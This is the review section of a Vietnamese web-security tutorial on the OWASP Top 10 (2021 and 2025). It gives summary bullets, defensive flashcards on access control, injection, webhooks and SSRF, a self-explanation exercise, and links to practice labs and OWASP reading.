Broken Access Control giữ hạng 1 và SSRF được gộp vào đó. Security Misconfiguration lên hạng 2. A06 cũ mở rộng thành *Software Supply Chain Failures* (hạng 3), nhấn mạnh cả chuỗi cung ứng (pipeline, artifact, dependency) chứ không chỉ "thư viện cũ". Có nhóm mới A10 *Mishandling of Exceptional Conditions* (xử lý lỗi sai, thất bại mở). Logging đổi thành *Security Logging and Alerting Failures*. Thông điệp chung: cấu hình và chuỗi cung ứng ngày càng là nguồn sự cố lớn.

</details>

---

## 20. Ôn tập

### 20.1. Tóm tắt

- Bảo mật là câu hỏi "nếu người gửi là kẻ xấu thì sao?" cho mọi dữ liệu đi qua ranh giới tin cậy.
- Bốn nguyên tắc nền: không tin đầu vào, phòng thủ nhiều lớp, mặc định từ chối, quyền tối thiểu; cộng thất bại an toàn.
- OWASP 2021: Access Control, Crypto, Injection, Design, Misconfig, Components, AuthN, Integrity, Logging, SSRF. Bản 2025 xếp lại, thêm chuỗi cung ứng và xử lý lỗi.
- A01 là lỗi nghiệp vụ, công cụ không bắt được: phải có test ma trận phân quyền.
- Injection xảy ra khi dữ liệu và lệnh đi chung kênh; tham số hóa tách kênh, allowlist cho tên cột.
- Webhook công khai được bảo vệ bằng chữ ký HMAC, so sánh thời gian hằng, timestamp, idempotency.
- SSRF mượn vị trí bên trong của server; phòng bằng allowlist, chặn IP nội bộ, egress proxy, IMDSv2.
- Log sự kiện bảo mật (không log secret), và biến log thành cảnh báo.

### 20.2. Flashcard

| Hỏi | Đáp |
|---|---|
| A01:2021? | Broken Access Control |
| A04:2021 khác A01 ở đâu? | Lỗi nằm trong thiết kế, code đúng đặc tả vẫn bị lạm dụng |
| XSS thuộc nhóm nào trong bản 2021? | A03 Injection |
| Vì sao không tham số hóa được `ORDER BY`? | Tham số chỉ thay giá trị, không thay tên cột/từ khóa |
| Escape XSS lúc nào? | Lúc in ra, theo ngữ cảnh |
| So sánh chữ ký bằng gì? | `MessageDigest.isEqual` (thời gian hằng) |
| `169.254.169.254` là gì? | Dịch vụ metadata cloud, địa chỉ link-local |
| Log4Shell là CVE nào, thuộc nhóm nào? | CVE-2021-44228, A06 |
| Công cụ nào bắt được A01 đáng tin? | Gần như không công cụ tự động nào; test tự viết |
| SAST, SCA, DAST khác nhau? | Đọc mã nguồn / quét dependency / tấn công app đang chạy |

### 20.3. Tự giải thích (Feynman)

Không nhìn bài, giải thích cho một người bạn không học IT: **"Vì sao một trang bán vé bị lộ thông tin khách, dù trang đó có đăng nhập đàng hoàng?"** Nếu bạn dùng được hình ảnh "có thẻ qua cổng tòa nhà không có nghĩa là vào được mọi phòng", bạn đã hiểu A01.

### 20.4. Luyện thêm

- **PortSwigger Web Security Academy** (portswigger.net/web-security): lab miễn phí cho SQL injection, XSS, SSRF, access control. Làm ít nhất một lab mỗi loại.
- **OWASP Juice Shop**: ứng dụng cố tình có lỗ hổng, chạy bằng Docker, có bảng điểm các thử thách.

## Đọc thêm

- OWASP Top 10:2021 (owasp.org/Top10) và OWASP Top 10:2025 (top10.owasp.org): đọc trang của từng nhóm, mục "How to Prevent" và danh sách CWE.
- OWASP API Security Top 10 (2023): bản dành cho API, đặc biệt API1 BOLA.
- OWASP Cheat Sheet Series (cheatsheetseries.owasp.org): *SQL Injection Prevention*, *Cross Site Scripting Prevention*, *Server Side Request Forgery Prevention*, *Logging*.
- OWASP ASVS: khi cần checklist chi tiết thay vì danh sách nhận thức.
- RFC 9457 *Problem Details for HTTP APIs*: định dạng lỗi ở mục 14.
